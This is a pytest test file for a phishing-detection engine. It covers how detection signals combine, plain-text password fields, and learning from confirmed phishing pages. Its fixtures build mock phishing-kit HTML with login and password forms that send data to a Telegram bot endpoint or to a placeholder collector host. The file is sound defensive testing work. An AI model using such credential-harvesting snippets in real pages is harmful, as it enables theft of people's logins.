"""Engines support each other inside one check (chain.py) and learn from human decisions between checks (learning.py)."""
import pytest

from modules.dataset import evaluate
from modules.engine import learning, score, source_match
from modules.engine.chain import combine
from modules.engine.network_signals import NetInfo
from modules.engine.page_signals import Page
from modules.engine.signals import Signal, parse
from modules.shared import event_listeners, events

INNOCENT = '<html><title>Ahmet | Portfolyo</title><body>' + '<p>Merhaba, projelerim burada.</p>' * 20 + '</body></html>'


def kit(action='/gonder', extra=''):
    rows = ''.join(f'<div class="r{chr(97 + i)}"><span id="s{chr(97 + i)}">x</span></div>' for i in range(20))
    return f'<html><body>{rows}<form action="{action}"><input name="user"><input type="password" name="pass"></form>{extra}</body></html>'


def total(signals):
    return sum(s.weight for s in signals)


def codes(signals):
    return {s.code for s in signals}


def sig(code, weight):
    return Signal(code, weight, 'x')


HOSTED = [sig('shared_host', 18), sig('risky_hosting', 10), sig('risky_dns', 8), sig('free_dns', 8)]


def test_hosting_alone_is_never_suspicious():
    out = combine([*HOSTED, sig('no_tls', 6)])
    assert score.level_for(score.squash(total(out))) == 'safe'
    assert codes(out) == codes(HOSTED) | {'no_tls'}   # the reasons are still shown


def test_hosting_backs_up_what_another_engine_found():
    lure = sig('brand_in_host', 45)
    out = combine([*HOSTED, lure])
    assert lure in out and total(out) == pytest.approx(45 + 18 + 0.25 * 26)
    assert score.squash(total(out)) > score.squash(45)


def test_a_platforms_age_does_not_vouch_for_a_page_on_it():
    old = sig('old_domain', -4)
    assert old not in combine([sig('shared_host', 18), sig('plain_password', 28), old])
    assert old in combine([sig('risky_hosting', 10), sig('plain_password', 28), old])


@pytest.mark.parametrize('label', ['Password *', 'Hasło: *', 'Mot de passe *', 'Şifreniz', 'Enter Passwórd *', 'Passworcl* *'])
def test_a_password_in_a_plain_text_box(label):
    form = '<form><label>E-mail</label><input type="text" name="_u1"><label>{}</label><input type="{}" name="_u2"></form>'
    url = 'https://0938472.weebly.com/'
    found = check(url, form.format(label, 'text'))
    assert 'plain_password' in codes(found) and score.level_for(score.squash(total(found))) == 'danger'
    assert 'plain_password' not in codes(check(url, form.format(label, 'password')))


@pytest.mark.parametrize('text', ['Şifremi unuttum', 'Never share your password with anyone', 'Wi-Fi password policy'])
def test_mentioning_a_password_is_not_asking_for_one(text):
    assert 'plain_password' not in codes(check('https://blog.example.com/', f'<form><p>{text}</p><input type="text" name="q"></form>'))


def test_a_brands_own_page_is_never_flagged_for_it():
    form = '<form><label>Şifre</label><input type="text"></form>'
    _, found, *_ = score.collect_url('https://www.yapikredi.com.tr/', fetch=lambda u: Page(u, 200, form), rdap=lambda d: None, trust=False)
    assert 'plain_password' not in codes(found)


def test_combining_is_order_independent_and_leaves_other_signals_alone():
    assert combine(HOSTED) == combine(HOSTED[::-1])
    plain = [sig('card_form', 12), sig('no_tls', 6)]
    assert combine(plain) == plain


@pytest.mark.parametrize('url', ['https://ahmet-portfolyo.vercel.app/', 'https://ahmetyilmaz.github.io/'])
def test_an_honest_page_on_a_free_host_is_safe(url):
    _, signals, *_ = score.collect_url(url, fetch=lambda u: Page(u, 200, INNOCENT), rdap=lambda d: None, network=lambda t: NetInfo(cert_bulk=60))
    assert 'shared_host' in codes(signals)
    assert score.level_for(score.squash(total(signals))) == 'safe'


def check(url, html):
    return score.collect_url(url, fetch=lambda u: Page(u, 200, html), rdap=lambda d: None)[1]


@pytest.fixture
def bus():
    events.clear_all()
    event_listeners.register_event_listeners()
    yield
    events.clear_all()


def test_a_confirmed_page_teaches_the_engine_and_can_be_taken_back(bus):
    copy = 'https://bambaska-adres.com/'
    before = check(copy, kit())
    assert 'source_clone' not in codes(before)
    events.publish(learning.CONFIRMED, learning.confirmed('https://ilk-site.com/a', kit()), strict=True)
    after = check(copy, kit())
    assert 'source_clone' in codes(after) and total(after) > total(before)
    events.publish(learning.WITHDRAWN, learning.withdrawn('https://ilk-site.com/a'), strict=True)
    assert check(copy, kit()) == before


@pytest.mark.parametrize('mailbox', [
    kit(extra='<script>fetch("https://api.telegram.org/bot123456789:AAE/sendMessage")</script>'),
    kit('https://toplayici-sunucu.xyz/al.php')])
def test_the_same_mailbox_is_the_same_operator(bus, mailbox):
    events.publish(learning.CONFIRMED, learning.confirmed('https://ilk-site.com/', mailbox), strict=True)
    # Another design altogether; only the place the data goes to is the same.
    other = '<html><body><h1>Kargo</h1>' + mailbox[mailbox.index('<form'):]
    assert 'known_actor' in codes(check('https://ikinci-site.com/', other))
    assert 'known_actor' not in codes(check('https://ikinci-site.com/', kit()))


@pytest.mark.parametrize('action', ['https://formspree.io/f/abc', 'https://www.paytr.com/odeme', 'https://x.vercel.app/al',
                                    'https://accounts.google.com/login', 'https://ilk-site.com/login', '/login'])
def test_services_honest_sites_use_are_not_an_operator(action):
    assert learning.confirmed('https://ilk-site.com/', kit(action))['mailboxes'] == []


def test_a_late_confirmation_does_not_undo_a_withdrawal():
    early = learning.confirmed('https://ilk-site.com/', kit())
    learning.on_withdrawn(learning.withdrawn('https://ilk-site.com/'))
    learning.on_confirmed(early)
    assert learning.known_sources() == []


def test_only_hashes_are_kept_and_builder_themes_are_not_learned():
    body = str(learning.confirmed('https://gizli-adres.com/yol?tc=123', kit()))
    assert 'gizli-adres' not in body and 'tc=123' not in body
    assert learning.confirmed('https://x.com/', kit(extra='<link href="/wp-content/a.css">'))['sketch'] == ''


def test_measurement_ignores_confirmations():
    learning.on_confirmed(learning.confirmed('https://ilk-site.com/', kit()))
    with evaluate.learned_from_tuning([]):
        assert source_match.index() == [] and learning.actor_signals(parse('https://a.com/'), kit()) == []
    assert len(source_match.index()) == 1


def test_an_unreadable_memory_is_ignored():
    learning.LEARNED_FILE.parent.mkdir(parents=True, exist_ok=True)
    learning.LEARNED_FILE.write_text('{bozuk')
    assert learning.learned() == []


def test_a_login_form_alone_is_not_suspicious_but_counts_next_to_evidence():
    form = [sig('bare_login', 8), sig('password_form', 6), sig('lure_words', 6)]
    assert score.level_for(score.squash(total(combine(form)))) == 'safe'
    assert total(combine([*form, sig('young_domain', 15)])) == 35
